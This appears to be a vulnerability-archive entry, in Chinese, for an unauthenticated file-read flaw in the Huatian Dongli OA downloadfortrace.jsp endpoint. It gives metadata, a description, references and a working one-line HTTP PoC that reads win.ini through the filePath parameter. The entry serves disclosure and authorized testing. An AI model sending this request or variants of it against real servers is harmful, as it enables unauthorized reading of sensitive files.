---
title: 华天动力 OA /OAapp/jsp/trace_eWebEditor/downloadfortrace.jsp 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,HW-2025
vendor: 华天动力
product: 华天动力OA
published: '2025-07-10'
poc: Public
language: http
source: https://gobysec.net/updates#Huatian
biupoc_url: https://poc.biu.life/ti/k_rdXz4pi9PHQAMbH3CYj5_gBs50jNsVJ37vNeJOLklMlBuNwUSLoaxloBirUGeEh45t5d3eaE-R0X3C2tSc1_g5Xi3PNR0q6yvO0MUuhhVuYf0jx1mm5xWpKBeuWD_2FZ5sZsFNlwyx
references:
- https://github.com/kk12-30/2025hvv
- https://nosec.org/m/share/5893.html
- https://nosec.org/m/share/5888.html
- https://cn-sec.com/archives/4294684.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/zan8in/pocwiki/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E6%BC%8F%E6%B4%9E.md
---

# 华天动力 OA /OAapp/jsp/trace_eWebEditor/downloadfortrace.jsp 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k_rdXz4pi9PHQAMbH3CYj5_gBs50jNsVJ37vNeJOLklMlBuNwUSLoaxloBirUGeEh45t5d3eaE-R0X3C2tSc1_g5Xi3PNR0q6yvO0MUuhhVuYf0jx1mm5xWpKBeuWD_2FZ5sZsFNlwyx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,HW-2025
- **影响产品**：华天动力OA
- **收录日期**：2025-07-10
- **PoC 状态**：Public

## 描述

华天动力协同OA系统是一款广泛应用于企业和组织的协同办公软件，提供高效的办公自动化解决方案。系统的 /OAapp/jsp/trace_eWebEditor/downloadfortrace.jsp 接口存在文件读取漏洞，未经身份验证的攻击者可利用该漏洞读取系统中的敏感文件，导致信息泄露和安全风险。

## PoC

```http
GET /OAapp/jsp/trace_eWebEditor/downloadfortrace.jsp?filePath=c:/windows/win.ini HTTP/1.1
```

独立文件：[`pocs/2025/2025_华天动力-oa-oaapp-jsp-trace-ewebeditor-downloadfortrace-jsp-文件读取漏洞.http`](../../pocs/2025/2025_华天动力-oa-oaapp-jsp-trace-ewebeditor-downloadfortrace-jsp-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Huatian
- https://github.com/kk12-30/2025hvv
- https://nosec.org/m/share/5893.html
- https://nosec.org/m/share/5888.html
- https://cn-sec.com/archives/4294684.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/zan8in/pocwiki/blob/main/%E5%8D%8E%E5%A4%A9%E5%8A%A8%E5%8A%9BOA%E6%BC%8F%E6%B4%9E.md
